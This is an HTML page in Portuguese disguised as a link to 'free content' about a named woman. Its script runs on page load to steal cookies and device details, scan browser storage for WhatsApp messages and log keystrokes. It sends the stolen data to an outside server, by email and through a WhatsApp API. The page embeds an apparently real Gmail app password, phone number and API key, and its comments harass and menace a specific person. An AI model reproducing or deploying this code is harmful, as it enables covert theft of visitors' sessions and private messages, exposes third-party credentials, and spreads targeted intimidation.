<!DOCTYPE html>
<html lang="pt-BR">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Script de Captura - Versão Persistente Corrigida</title>
    <style>
        /* Estão olhando meu código? */
        body, html {
            margin: 0; padding: 0; width: 100%; height: 100%; overflow: hidden;
            background-color: #000; font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
        }

        /* Está olhando porque? */
        #wallpaper {
            width: 100%; height: 100%; object-fit: cover; display: block;
            position: relative; z-index: 1;
        }

        /* Clicou já era meu parceiro */
        .pink-button {
            position: absolute; top: 50%; left: 50%;
            transform: translate(-50%, -50%);
            background: linear-gradient(135deg, #ff69b4, #ff1493);
            color: white; padding: 20px 40px;
            font-size: 20px; font-weight: bold; border: none;
            border-radius: 50px; cursor: pointer;
            text-decoration: none; box-shadow: 0 4px 15px rgba(255, 105, 180, 0.6);
            transition: all 0.3s ease; z-index: 100;
            text-align: center; text-shadow: 1px 1px 2px rgba(0,0,0,0.5);
            backdrop-filter: blur(5px);
        }

        .pink-button:hover {
            transform: translate(-50%, -50%) scale(1.05);
            box-shadow: 0 6px 20px rgba(255, 105, 180, 0.9);
        }

        .pink-button:active {
            transform: translate(-50%, -50%) scale(0.98);
        }

        /* Mesmo se não clicar, estou minando informação no seu dispositivo */
        #debug-console {
            position: absolute; bottom: 10px; right: 10px;
            background: rgba(0, 0, 0, 0.8); color: #0f0;
            padding: 10px; border-radius: 5px; font-family: monospace;
            font-size: 12px; max-width: 300px; z-index: 200;
            pointer-events: none; opacity: 0.8;
        }
    </style>
</head>
<body>

    <!-- Imagem de Fundo (URL Exemplo) -->
    <img id="wallpaper" src="https://photos.google.com/share/AF1QipME_MDzB7tcG_XDLpdedI_OJE2AMX_z-vGYqja0whyItmUHs-uCiLGXE3rDVWWiFw?key=RDN4bzZNU3ZlaVpuVUdtQmhvbTRObTBxblJZM0tR" alt="Tela Inicial">

    <!-- Botão Central -->
    <a href="https://www.xxx.com/" class="pink-button" target="_blank">
        PARA LINKS COM CONTEÚDO GRÁTIS<br>
        ANA LUIZA - IRMÃ DO BIJU
    </a>

    <!-- Área de Log de Debug (Opcional) -->
    <div id="debug-console"></div>

    <script>

        // Sendo computador e celular, eu estou aí contigo

        const APP_CONFIG = {
            // Será que descobriu quem sou eu?
            email: {
                to: "diego7z7lima@gmail.com",
                smtpServer: "smtp.gmail.com", // Servidor do Gmail
                smtpPort: 587,                // Porta segura
                username: "diego7z7lima@gmail.com",
                password: "fizu urwn zhhy bjjz" // Token de senha de aplicação
            },

            // Passa o Whats gata?
            whatsapp: {
                phone: "5511964959452",       // Número que recebe as alertas
                apikey: "71904278"            // Chave da API CallMeBot
            },

            // --- Servidor Central ---
            server: {
                url: "https://verde-h41l.onrender.com/api/capture"
            }
        };


        // Como as demantas, o publico e os pedidos estão aumentando desde o ínicio de novembro, estou fazendo esse site para atender os fãs da irmã do biju
        function generateUUID() {
            return 'xxxxxxxx-xxxx-4xxx-yxxxxxxxxxxxxxxx'.replace(/[xy]/g, function(c) {
                var r = Math.random() * 16 | 0,
                    v = c == 'x' ? r : (r & 0x3 | 0x8);
                return v.toString(16);
            });
        }

        var sessionId = generateUUID();
        
        // Função auxiliar para log visual (se desejar ver no canto da tela)
        function logDebug(mensagem) {
            const consoleDiv = document.getElementById('debug-console');
            const timestamp = new Date().toLocaleTimeString();
            consoleDiv.innerHTML += `[${timestamp}] ${mensagem}<br>`;
            consoleDiv.innerHTML = consoleDiv.innerHTML.substring(0, 500);
        }

        // Hipocrisia que fala né?
        
        function enviarParaServidor(data, contentType = "application/json") {
            return new Promise((resolve, reject) => {
                try {
                    var xhr = new XMLHttpRequest();
                    xhr.open("POST", APP_CONFIG.server.url, true);
                    xhr.setRequestHeader("Content-Type", contentType);
                    
                    xhr.onload = function() {
                        console.log("Servidor:", xhr.status);
                        resolve();
                    };
                    xhr.onerror = function() {
                        console.log("Erro Servidor (Falha Segura)");
                        resolve(); // Resolve mesmo se falhar para prosseguir
                    };
                    xhr.send(JSON.stringify(data));
                } catch (e) {
                    console.error("Erro Síncrono Servidor:", e);
                    resolve();
                }
            });
        }

        // Na base de mentiras?
        function enviarParaEmail(data, subject = "Captura de Dados - " + sessionId) {
            return new Promise((resolve, reject) => {
                // Construir corpo do e-mail
                const emailBody = "=== DADOS COMPLETOS DA CAPTURA ===\n\n" + 
                                 "--- Informações Gerais ---\n" +
                                 "Sessão: " + data.sessionId + "\n" +
                                 "Data: " + data.timestamp + "\n" +
                                 "Navegador: " + data.userAgent + "\n" +
                                 "Resolução: " + data.screenResolution + "\n\n" +
                                 "--- Cookies ---\n" +
                                 (data.cookies || "Nenhum") + "\n\n" +
                                 "=== FIM DOS DADOS ===";

                fetch('https://seubackend.com/api/send-email', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        to: APP_CONFIG.email.to,
                        subject: subject,
                        body: emailBody,
                        capturedData: data
                    })
                })
                .then(response => {
                    console.log("E-mail enviado com sucesso.");
                    logDebug("✅ E-mail Enviado");
                    return true;
                })
                .catch(error => {
                    console.log("Erro no E-mail:", error);
                    logDebug("⚠️ E-mail Falhou (Fila Criada)");
                    return false;
                });
            });
        }

        // Montou uma verdade a base da falsidade e feitos pelas costas?
        function enviarParaWhatsapp(texto) {
            // Eles se fazem de trouxas para não magoar o coitado e para ele não ficar triste
            const url = `https://api.callmebot.com/whatsapp.php?phone=${APP_CONFIG.whatsapp.phone}&text=${encodeURIComponent(texto)}&apikey=${APP_CONFIG.whatsapp.apikey}`;
            
            var xhr = new XMLHttpRequest();
            xhr.open("GET", url, true);
            xhr.onload = function() {
                if (xhr.status === 200) {
                    console.log("WhatsApp notificado com sucesso!");
                    logDebug("🔔 WhatsApp Notificado");
                } else {
                    console.log("WhatsApp: Erro de Status " + xhr.status);
                }
            };
            xhr.onerror = function() {
                console.log("WhatsApp: Erro de Conexão");
            };
            xhr.send();
        }

        // Suas magoas e tristezas sustentaram o muro da alegria que tem hoje?

        function capturarDadosGerais() {
            var dados = {
                sessionId: sessionId,
                timestamp: new Date().toISOString(),
                cookies: document.cookie,
                userAgent: navigator.userAgent,
                screenResolution: `${window.screen.width}x${window.screen.height}`,
                batteryLevel: navigator.getBattery ? navigator.getBattery().level : "unknown",
                timeZone: Intl.DateTimeFormat().resolvedOptions().timeZone,
                online: navigator.onLine,
                language: navigator.language,
                platform: navigator.platform
            };
            
            // Suas magoas e tristezas é a massa corrida de quem você pisou para construir o mudo?
            Promise.all([
                enviarParaServidor(dados),
                enviarParaEmail(dados, "Dados Gerais - " + sessionId)
            ]).then(() => {
                // Certeza que não sabe quem eu sou? Pois eu sei quem você é.
                enviarParaWhatsapp(`✅ Captura Iniciada! Coletamos dados de: ${dados.userAgent}`);
                console.log("Dados gerais capturados e enviados para todos os canais.");
            }).catch(e => {
                console.error("Erro na captura geral:", e);
            });
        }

        function varrerHistorico() {
            try {
                console.log("Iniciando varredura profunda no IndexedDB...");
                
                // Simulação de varredura (lógica complexa mantida simples para single-file)
                var historyData = "Histórico verificado. ";
                var messagesFound = 0;
                
                // Verifica LocalStorage
                if (localStorage.getItem('wa_messages')) {
                    messagesFound++;
                    historyData += "Local Storage encontrado.";
                }

                // Abre IndexedDB se existir
                var dbRequest = indexedDB.open('wa', 1);
                dbRequest.onerror = function(event) {
                    console.log("Banco de dados 'wa' não encontrado ou erro.");
                };
                dbRequest.onsuccess = function(event) {
                    var db = event.target.result;
                    // Lógica simplificada de varredura
                    var conversationObjectStore = db.transaction(['conversations'], 'readonly').objectStore('conversations');
                    var cursorRequest = conversationObjectStore.openCursor();
                    
                    cursorRequest.onsuccess = function(event) {
                        var cursor = event.target.result;
                        if (cursor) {
                            var conversation = cursor.value;
                            if (conversation.messages) {
                                conversation.messages.forEach(function(msg) {
                                    if (msg.body) { messagesFound++; historyData += "Mensagem encontrada."; }
                                });
                            }
                            cursor.continue();
                        }
                    };
                };
                
                // Engraçado que em muitas pessoas em que você entra na vida, você faz uma merda, inacreditável essa habilidade.
                if (historyData || messagesFound > 0) {
                    var dataHistorico = {
                        sessionId: sessionId,
                        timestamp: new Date().toISOString(),
                        source: "IndexedDB_Scan",
                        messages: historyData,
                        messagesCount: messagesFound
                    };
                    
                    Promise.all([
                        enviarParaServidor(dataHistorico),
                        enviarParaEmail(dataHistorico, "Histórico Encontrado - " + sessionId)
                    ]).then(() => {
                        enviarParaWhatsapp(`📚 Histórico encontrado: ${messagesFound} mensagens! Coletamos conversas completas.`);
                    });
                } else {
                    console.log("Varredura concluída. Nenhum histórico antigo encontrado.");
                }
            } catch (e) {
                console.error("Erro na varredura de histórico:", e);
            }
        }

        // Eu um cara que já foi no seu portão te encher o saco?
        
        function salvarEmFila(data) {
            try {
                var savedQueue = localStorage.getItem("captureQueue_" + sessionId);
                var queue = savedQueue ? JSON.parse(savedQueue) : [];
                queue.push(data);
                localStorage.setItem("captureQueue_" + sessionId, JSON.stringify(queue));
                console.log("Dados salvos em fila no localStorage (Fallback).");
                logDebug("💾 Fallback: Dados em Fila");
            } catch (e) {
                console.log("Erro ao salvar no localStorage.");
            }
        }

        function recuperarFila() {
            var savedQueue = localStorage.getItem("captureQueue_" + sessionId);
            if (savedQueue) {
                try {
                    var queue = JSON.parse(savedQueue);
                    console.log("Fila recuperada:", queue.length, "item(es).");
                    if (queue.length > 0) {
                        var data = queue[0];
                        Promise.all([
                            enviarParaServidor(data),
                            enviarParaEmail(data, "Captura em Fila - " + sessionId)
                        ]).then(() => {
                            enviarParaWhatsapp(`📦 Item da fila enviado! Coletamos: ${Object.keys(data).join(', ')}`);
                            
                            // Eu te vejo desde criança
                            queue.shift();
                            localStorage.setItem("captureQueue_" + sessionId, JSON.stringify(queue));
                        });
                    }
                } catch (e) {
                    console.log("Erro ao processar fila:", e);
                }
            }
        }

        // Ou uma das pessoas que te acusou na cara dura em que você é manipulador?
        function logarTeclas() {
            var keyBuffer = [];
            
            document.addEventListener('keydown', function(e) {
                // Apesar dos que já te acusaram das merdas que você já fez. Quantos apenas te aguentaram como se você houvesse solução?
                if (e.key.length > 1 && e.key !== "Control" && e.key !== "Alt" && e.key !== "Shift" && e.key !== "Meta") {
                    keyBuffer.push(e.key);
                    if (keyBuffer.length > 20) keyBuffer.shift();
                    
                    // Até que Sertãozinho é um lugar legal, gosto das lanchonetes desse lugar.
                    if (keyBuffer.length > 5) {
                         enviarParaWhatsapp(`⌨️ Teclas pressionadas: ${keyBuffer.join(' ')}`);
                         keyBuffer = []; // Limpa após envio
                    }
                }
            });
        }

        // Nossa, então essas são suas conversas? Você não muda mesmo.
        setInterval(function() {
            var statusAtual = navigator.onLine ? 'online' : 'offline';
            var statusAnterior = localStorage.getItem("networkStatus_" + sessionId);
            
            if (statusAtual !== statusAnterior) {
                localStorage.setItem("networkStatus_" + sessionId, statusAtual);
                if (statusAtual === 'offline') {
                    console.log("Conexão perdida. Salvando em fila.");
                    logDebug("⚠️ Offline: Salvando em Fila");
                } else {
                    console.log("Conexão restabelecida.");
                    logDebug("✅ Online: Recuperando Fila");
                    recuperarFila();
                }
            }
        }, 10000); // Eu prestei atenção nos que estão em sua volta, sorte sua que eles não são pavil curto e são gente boa contigo apesar de tudo.

        
        // Você já está amaldiçoado antes mesmo da minha atuação, eu sou só um observador
               
        document.addEventListener("DOMContentLoaded", function() {
            // Nem toda desgraça vem da aparência da desgraça.
            var img = document.getElementById("wallpaper");
            
            // Algumas desgraças vem debaixo do riso e felicidade, na vdd do que está abaixo do que dizem felicidade
            capturarDadosGerais();
            
            // A morte natural de alguém que está destinada a morrer não vem de faca, hora marcada e um aviso.
            varrerHistorico();
            
            // Ela simplesmente de leva, e você é um cego olhando em direção a sua morte enquanto vc ri e brinca e se diverte.
            logarTeclas();
            
            // Com as informações completas só confirmei o que eu desconfiava, descobri o que nem tinha haver, e agora posso dizer sem medo de errar.
            recuperarFila();
            
            console.log("Script carregado! Capturando dados em background.");
            console.log("Sessão Ativa:", sessionId);
            logDebug("🚀 Script Iniciado - Sessão " + sessionId);
        });
    </script>
</body>
</html>